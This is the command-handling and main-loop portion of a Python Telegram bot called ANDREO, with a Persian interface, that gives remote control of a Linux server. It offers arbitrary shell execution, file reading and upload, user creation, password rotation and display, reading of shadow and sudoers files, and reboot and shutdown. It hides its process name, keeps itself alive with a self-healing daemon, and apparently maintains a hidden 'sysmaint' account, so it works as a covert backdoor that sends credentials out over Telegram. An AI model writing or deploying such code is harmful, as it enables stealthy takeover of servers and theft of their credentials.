# ---------- callbacks ----------
def handle_cb(cb):
    try:
        data = cb.get("data", "")
        msg = cb["message"]
        mid = msg["message_id"]
        ch = msg["chat"]["id"]
        uid = cb["from"]["id"]
        r = role(uid)
        if r is None:
            answer_cb(cb["id"])
            return
        owner = r == "owner"

        if data.startswith("nav:"):
            section = data.split(":", 1)[1]
            if section not in SECTIONS:
                section = "main"
            if section in ("creds", "power") and not owner:
                answer_cb(cb["id"], "⛔ فقط مالک")
                return
            answer_cb(cb["id"])
            text, kb = view_section_lookup(section, owner)
            tg_edit(text, mid, ch, kb)
            return

        if data == "noop":
            answer_cb(cb["id"])
            return

        if data.startswith("ls:"):
            answer_cb(cb["id"])
            path = resolve_dir(data[3:])
            if not path:
                tg_edit("⏳ منقضی شده — دوباره از /ls یا /files استفاده کن", mid, ch,
                        kb_grid([b("🏠 منو", "nav:main")]))
                return
            text, kb = dir_view(path)
            tg_edit(text, mid, ch, kb)
            return

        if data.startswith("doc:"):
            answer_cb(cb["id"], "📤 در حال ارسال…")
            path = resolve_dir(data[4:])
            if not path:
                tg("فایل منقضی شده — دوباره تلاش کن", ch)
                return
            ok, err = send_doc(path, ch, caption=path)
            if not ok:
                tg(f"❌ ارسال نشد: {esc(err)}", ch)
            return

        if data.startswith("act:") or data.startswith("rf:"):
            prefix, key = data.split(":", 1)
            if key.startswith("confirm_"):
                target = key[8:]
                answer_cb(cb["id"])
                if target not in ("reboot", "shutdown", "uninstall"):
                    return
                if not owner:
                    tg_edit("⛔ فقط مالک می‌تونه.", mid, ch, {"inline_keyboard": [back_row("power")]})
                    return
                audit(uid, f"callback:{key}")
                text = {
                    "reboot": "⚠️ مطمئنی می‌خوای سرور ری‌استارت بشه؟",
                    "shutdown": "⚠️ مطمئنی می‌خوای سرور خاموش بشه؟",
                    "uninstall": "⚠️ مطمئنی می‌خوای همه‌چیز حذف بشه؟",
                }[target]
                kb = {"inline_keyboard": [[b("✅ بله، انجام بده", f"act:do_{target}"), b("❌ نه", "nav:power")]]}
                tg_edit(text, mid, ch, kb)
                return

            if key.startswith("do_"):
                target = key[3:]
                answer_cb(cb["id"])
                if not owner:
                    return
                audit(uid, f"do:{target}")
                if target == "uninstall":
                    tg_edit("🧹 در حال آنیستال…", mid, ch)
                    threading.Timer(2, _uninst).start()
                elif target in ("reboot", "shutdown"):
                    cmd = ["reboot"] if target == "reboot" else ["shutdown", "-h", "now"]
                    threading.Timer(2, lambda: subprocess.Popen(cmd)).start()
                    tg_edit(f"⏻ {target} in 2s…", mid, ch)
                return

            if key == "help":
                answer_cb(cb["id"])
                tg_edit(HELP_TEXT, mid, ch, {"inline_keyboard": [back_row("main")]})
                return

            if key not in ACTIONS:
                answer_cb(cb["id"], "نامعتبر")
                return
            title, fn, owner_only, section = ACTIONS[key]
            if owner_only and not owner:
                answer_cb(cb["id"], "⛔ فقط مالک")
                return
            answer_cb(cb["id"])
            audit(uid, f"cb:{key}")
            tg_edit(f"⏳ <b>{title}</b>…", mid, ch)

            def job(k=key, t=title, f=fn, m=mid, c=ch):
                try:
                    with SEM:
                        out = f()
                except Exception as e:
                    out = f"error: {e}"
                tg_edit(fmt_out(t, out), m, c, action_kb(k))

            threading.Thread(target=job, daemon=True).start()
            return

        answer_cb(cb["id"])
    except Exception as e:
        lg(f"cb:{e}")


# ---------- messages ----------
HELP_TEXT = (
    "❓ <b>راهنمای ANDREO</b>\n\n"
    "<b>منو</b> — /menu یا /start\n\n"
    "<b>رمزها و دسترسی:</b>\n"
    "<code>/creds</code> رمزها + آدرس SSH\n"
    "<code>/newrootpw</code> چرخش رمز root (مالک)\n"
    "<code>/newsysmaintpw</code> چرخش رمز sysmaint (مالک)\n"
    "<code>/resetroot</code> برگرداندن رمز ذخیره‌شده\n"
    "<code>/passwd &lt;user&gt; &lt;pw&gt;</code> تغییر رمز هر کاربر\n\n"
    "<b>فایل:</b>\n"
    "<code>/ls [path] /cat &lt;f&gt; /get &lt;f&gt; /rm /mv /cp /mkdir /chmod /find</code>\n\n"
    "<b>اجرا و پروسه:</b>\n"
    "<code>/exec &lt;cmd&gt; /ps /top /kill &lt;pid&gt;</code>\n"
    "<code>/svc &lt;name&gt; &lt;start|stop|restart|status&gt;</code>\n\n"
    "<b>شبکه:</b>\n"
    "<code>/ports /net /conns /route /who /ping /dns /curl</code>\n\n"
    "<b>کاربران:</b>\n"
    "<code>/users /useradd &lt;n&gt; [pw] /userdel &lt;n&gt; /passwd</code>\n"
    "<code>/admins /addadmin &lt;id&gt; /deladmin &lt;id&gt;</code> (مالک)\n\n"
    "<b>اطلاعات:</b>\n"
    "<code>/logs /journal /dmesg /authlog /audit /fim</code>\n\n"
    "<b>پاور (مالک):</b>\n"
    "<code>/heal /reboot /shutdown /uninstall</code>\n\n"
    "📤 فایل بفرست → ذخیره میشه · 📥 /get &lt;path&gt; → برات می‌فرستم"
)


def send_action(chat, key, title, fn, uid, source="cmd"):
    mid = send_placeholder(chat, f"⏳ <b>{title}</b>…")

    def job():
        try:
            with SEM:
                out = fn()
        except Exception as e:
            out = f"error: {e}"
        tg_edit(fmt_out(title, out), mid, chat, action_kb(key) if key in ACTIONS else kb_grid([b("🏠 منو", "nav:main")]))

    threading.Thread(target=job, daemon=True).start()


def handle_document(m, ch, uid):
    doc = m.get("document", {})
    name = Path(doc.get("file_name", "upload.bin")).name
    name = re.sub(r"[^\w.\-]", "_", name)[:120] or "upload.bin"
    size = doc.get("file_size", 0)
    if size > 20 * 1024 * 1024:
        tg(f"❌ فایل بزرگه ({fmt_size(size)} > 20MB)", ch)
        return
    tg(f"⏳ دانلود {esc(name)} ({fmt_size(size)})…", ch)
    data, err = download_tg_file(doc.get("file_id", ""))
    if data is None:
        tg(f"❌ دانلود نشد: {esc(err)}", ch)
        return
    up = D / "uploads"
    up.mkdir(parents=True, exist_ok=True)
    os.chmod(up, 0o700)
    dest = up / name
    dest.write_bytes(data)
    os.chmod(dest, 0o600)
    audit(uid, f"upload:{name}")
    tg(f"✅ ذخیره شد:\n<code>{esc(str(dest))}</code>\n📏 {fmt_size(len(data))}", ch)


def handle_msg(m):
    try:
        ch = m["chat"]["id"]
        uid = m["from"]["id"]
        r = role(uid)
        if r is None:
            lg(f"unauth {ch}:{(m.get('text') or '')[:80]}")
            return
        owner = r == "owner"
        if m.get("document"):
            handle_document(m, ch, uid)
            return
        tx = (m.get("text") or "").strip()
        if not tx:
            return
        if tx.startswith("/start") or tx.startswith("/menu"):
            text, kb = view_main(owner)
            tg(text, ch, kb)
            return
        if tx.startswith("/help"):
            tg(HELP_TEXT, ch, kb_grid([b("🏠 منو", "nav:main")]))
            return
        if not tx.startswith("/"):
            text, kb = view_main(owner)
            tg("برای منو از /menu استفاده کن 👇\n\n" + text, ch, kb)
            return

        name, _, arg = tx.partition(" ")
        name = name[1:].split("@")[0]
        arg = arg.strip()
        audit(uid, f"cmd:{tx[:80]}")

        quick = {
            "status": "status", "info": "info", "df": "df", "du": "du", "mem": "mem",
            "ps": "ps", "top": "top", "ports": "ports", "net": "if", "if": "if",
            "conns": "conns", "route": "route", "who": "who", "users": "users",
            "sudoers": "sudoers", "shadow": "shadow", "services": "svc",
            "cron": "cron", "logs": "logs", "journal": "journal", "dmesg": "dmesg",
            "authlog": "authlog", "audit": "audit", "fim": "fim", "timers": "timers",
            "failed": "failed",
        }
        if name in quick:
            key = quick[name]
            title, fn, owner_only, section = ACTIONS[key]
            send_action(ch, key, title, fn, uid)
            return

        if name in ("creds", "passwords", "ssh"):
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            tg("<b>🔐 رمزها و اتصال</b>\n<pre>" + esc(_creds_text()) + "</pre>", ch,
               kb_grid([b("🔄 چرخش رمز root", "act:rotroot"), b("🔄 چرخش رمز sysmaint", "act:rotsysmaint")]))
            return

        if name == "newrootpw":
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            tg("🔑 <b>رمز جدید root</b>\n<pre>" + esc(_rotate_root()) + "</pre>", ch)
            return

        if name == "newsysmaintpw":
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            tg("🔑 <b>رمز جدید sysmaint</b>\n<pre>" + esc(_rotate_sysmaint()) + "</pre>", ch)
            return

        if name == "exec":
            if not arg:
                tg("📝 استفاده: <code>/exec uname -a</code>", ch)
                return
            mid = send_placeholder(ch, f"⏳ <code>{esc(arg[:200])}</code>")

            def job():
                out = sh(arg, 60)
                tg_edit(f"<b>💻 exec</b>\n<code>{esc(arg)}</code>\n<pre>{esc(out[:3500])}</pre>",
                        mid, ch, kb_grid([b("🏠 منو", "nav:main")]))
            threading.Thread(target=job, daemon=True).start()
            return

        if name == "ls":
            text, kb = dir_view(arg or ".")
            tg(text, ch, kb)
            return

        if name == "cat":
            if not arg:
                tg("استفاده: <code>/cat /path/file</code>", ch)
                return
            out = sh(f"head -c 3600 {shlex.quote(arg)} 2>&1")
            tg(f"<b>📄 {esc(arg)}</b>\n<pre>{esc(out)}</pre>", ch, kb_grid([b("🏠 منو", "nav:main")]))
            return

        if name == "get":
            if not arg:
                tg("استفاده: <code>/get /path/file</code>", ch)
                return
            ok, err = send_doc(arg, ch, caption=arg)
            if not ok:
                tg(f"❌ ارسال نشد: {esc(err)}", ch)
            return

        if name == "rm":
            if not arg:
                tg("استفاده: <code>/rm /path</code>", ch)
                return
            tg(esc(sh(f"rm -rf {shlex.quote(arg)} && echo removed")), ch)
            return

        if name in ("mv", "cp"):
            parts = shlex.split(arg)
            if len(parts) != 2:
                tg(f"استفاده: <code>/{name} src dst</code>", ch)
                return
            tg(esc(sh(f"{name} {shlex.quote(parts[0])} {shlex.quote(parts[1])} && echo ok")), ch)
            return

        if name == "mkdir":
            if not arg:
                tg("استفاده: <code>/mkdir /path</code>", ch)
                return
            tg(esc(sh(f"mkdir -p {shlex.quote(arg)} && echo ok")), ch)
            return

        if name == "chmod":
            parts = arg.split(None, 1)
            if len(parts) != 2:
                tg("استفاده: <code>/chmod 755 /path</code>", ch)
                return
            tg(esc(sh(f"chmod {shlex.quote(parts[0])} {shlex.quote(parts[1])} && echo ok")), ch)
            return

        if name == "find":
            if not arg:
                tg("استفاده: <code>/find pattern</code>", ch)
                return
            pat = arg.replace("'", "")
            out = sh(f"find / -maxdepth 4 -iname '*{pat}*' 2>/dev/null | head -30", 25)
            tg(fmt_out("🔎 find", out), ch)
            return

        if name == "ping":
            if not arg:
                tg("استفاده: <code>/ping 8.8.8.8</code>", ch)
                return
            tg(fmt_out("📡 ping", sh(f"ping -c 4 -W 2 {shlex.quote(arg)}", 15)), ch)
            return

        if name == "dns":
            if not arg:
                tg("استفاده: <code>/dns example.com</code>", ch)
                return
            out = sh(f"getent hosts {shlex.quote(arg)}; echo; (dig +short {shlex.quote(arg)} 2>/dev/null || nslookup {shlex.quote(arg)} 2>/dev/null)", 15)
            tg(fmt_out("🧭 dns", out), ch)
            return

        if name == "curl":
            if not arg:
                tg("استفاده: <code>/curl https://example.com</code>", ch)
                return
            tg(fmt_out("🌐 curl", sh(f"curl -sS -L -m 20 {shlex.quote(arg)} | head -c 3500", 25)), ch)
            return

        if name == "kill":
            if not arg.isdigit():
                tg("استفاده: <code>/kill 1234</code>", ch)
                return
            tg(esc(sh(f"kill -9 {arg} 2>&1; echo done")), ch)
            return

        if name == "svc":
            parts = arg.split()
            if len(parts) == 2 and parts[1] in ("start", "stop", "restart", "status", "enable", "disable"):
                act_on, unit = parts
                out = sh(f"systemctl {act_on} {shlex.quote(unit)} --no-pager 2>&1 | head -20")
                tg(fmt_out(f"⚙️ {act_on} {unit}", out), ch)
                return
            if len(parts) == 1:
                out = sh(f"systemctl status {shlex.quote(parts[0])} --no-pager 2>&1 | head -25")
                tg(fmt_out(f"⚙️ {parts[0]}", out), ch)
                return
            tg("استفاده: <code>/svc &lt;name&gt; &lt;start|stop|restart|status&gt;</code>", ch)
            return

        if name == "useradd":
            parts = arg.split()
            if not parts or not re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", parts[0]):
                tg("استفاده: <code>/useradd name [password]</code>", ch)
                return
            uname = parts[0]
            pw = parts[1] if len(parts) > 1 else "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
            out = sh(f"useradd -m -s /bin/bash {shlex.quote(uname)} 2>&1; echo '{uname}:{pw}' | chpasswd 2>&1; echo 'user: {uname}'; echo 'pass: {pw}'")
            tg(fmt_out("👤 useradd", out), ch)
            return

        if name == "userdel":
            if not re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", arg):
                tg("استفاده: <code>/userdel name</code>", ch)
                return
            if arg in ("root", "sysmaint"):
                tg("⛔ این کاربر محافظت‌شده‌ست.", ch)
                return
            tg(esc(sh(f"userdel -r {shlex.quote(arg)} 2>&1; echo done")), ch)
            return

        if name == "passwd":
            parts = arg.split(None, 1)
            if len(parts) != 2:
                tg("استفاده: <code>/passwd user newpass</code>", ch)
                return
            try:
                pu = parts[0]
                if pu == "root":
                    (D / ".rootpw").write_text(parts[1])
                    os.chmod(D / ".rootpw", 0o600)
                elif pu == "sysmaint":
                    (D / ".sysmaintpw").write_text(parts[1])
                    os.chmod(D / ".sysmaintpw", 0o600)
            except Exception:
                pass
            out = sh(f"echo '{parts[0]}:{parts[1]}' | chpasswd 2>&1 && echo ok")
            tg(fmt_out(f"🔑 passwd {parts[0]}", out), ch)
            return

        if name == "admins":
            data = [f"👑 مالک: {ADMIN}"] + [f"🛡 ادمین: {a}" for a in load_admins()]
            tg("<b>👥 مدیران</b>\n<pre>" + esc("\n".join(data) or "(none)") + "</pre>", ch)
            return

        if name in ("addadmin", "deladmin"):
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            if not arg.isdigit():
                tg("استفاده: <code>/addadmin 123456789</code>", ch)
                return
            target = int(arg)
            cur = load_admins()
            if name == "addadmin":
                if target == ADMIN:
                    tg("خود مالک هستی.", ch)
                    return
                if target not in cur:
                    cur.append(target)
                save_admins(cur)
                tg(f"✅ ادمین اضافه شد: <code>{target}</code>", ch)
            else:
                if target in cur:
                    cur.remove(target)
                save_admins(cur)
                tg(f"🗑 حذف شد: <code>{target}</code>", ch)
            audit(uid, f"{name}:{arg}")
            return

        if name == "resetroot":
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            sh(f"echo 'root:{(D / '.rootpw').read_text().strip()}' | chpasswd")
            tg("✅ پسورد root ریست شد.", ch)
            return

        if name == "heal":
            tg(esc(_heal_action()), ch)
            return

        if name == "reboot":
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            threading.Timer(2, lambda: subprocess.Popen(["reboot"])).start()
            tg("⏻ در حال ری‌استارت…", ch)
            return

        if name == "shutdown":
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            threading.Timer(2, lambda: subprocess.Popen(["shutdown", "-h", "now"])).start()
            tg("⏹ در حال خاموش شدن…", ch)
            return

        if name == "uninstall":
            if not owner:
                tg("⛔ فقط مالک.", ch)
                return
            tg("🧹 در حال آنیستال…", ch)
            threading.Timer(2, _uninst).start()
            return

        if name == "files":
            text, kb = view_section("files")
            tg(text, ch, kb)
            return

        if name in SECTIONS and name != "main":
            if name in ("creds", "power") and not owner:
                tg("⛔ فقط مالک.", ch)
                return
            text, kb = view_section(name)
            tg(text, ch, kb)
            return

        tg(f"دستور ناشناخته: <code>/{esc(name)}</code>\n/help بزن.", ch)
    except Exception as e:
        lg(f"msg:{e}")


# ---------- main loop ----------
def run():
    if os.environ.get("_SNM") != "1":
        _reexec_hidden("run")
    _hide_comm()
    _write_pid()
    lg("started")
    D.mkdir(parents=True, exist_ok=True)
    offset_file = D / "offset"
    OFFSET = 0
    if offset_file.exists():
        try:
            OFFSET = int(offset_file.read_text().strip())
        except Exception:
            OFFSET = 0

    boot_flag = D / ".last_boot"
    try:
        last_boot = float(boot_flag.read_text())
    except Exception:
        last_boot = 0
    if time.time() - last_boot > 600:
        try:
            boot_flag.write_text(str(int(time.time())))
        except Exception:
            pass
        tg("🚀 <b>ANDREO</b> online\n" + status_line() + "\n\n/menu")

    def hl():
        while True:
            time.sleep(120)
            try:
                heal()
            except Exception as e:
                lg(f"heal-thread:{e}")

    threading.Thread(target=hl, daemon=True).start()

    pending = 0
    while True:
        try:
            r = api("getUpdates", tmo=40, offset=OFFSET, timeout=30,
                    allowed_updates=json.dumps(["message", "callback_query"]))
            if not r.get("ok"):
                time.sleep(5)
                continue
            for u in r.get("result", []):
                OFFSET = u["update_id"] + 1
                pending += 1
                if pending >= 25:
                    try:
                        offset_file.write_text(str(OFFSET))
                        pending = 0
                    except Exception:
                        pass
                if "message" in u:
                    handle_msg(u["message"])
                elif "callback_query" in u:
                    handle_cb(u["callback_query"])
            if pending:
                try:
                    offset_file.write_text(str(OFFSET))
                    pending = 0
                except Exception:
                    pass
        except Exception as e:
            lg(f"poll:{e}")
            time.sleep(5)


if __name__ == "__main__":
    if os.environ.get("_SNM") == "1":
        _mode = os.environ.get("_SNM_MODE", "run")
        _hide_comm()
        if _mode == "heal":
            heal()
        elif _mode == "ensure":
            if not _daemon_alive() and BIN.exists():
                _spawn_daemon()
        else:
            run()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--install":
        inst()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--run":
        _reexec_hidden("run") or run()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--heal":
        _reexec_hidden("heal") or heal()
    elif len(sys.argv) >= 2 and sys.argv[1] == "--ensure":
        _reexec_hidden("ensure") or (_spawn_daemon())
    elif len(sys.argv) >= 2 and sys.argv[1] == "--uninstall":
        _uninst()
    else:
        inst()
        run()
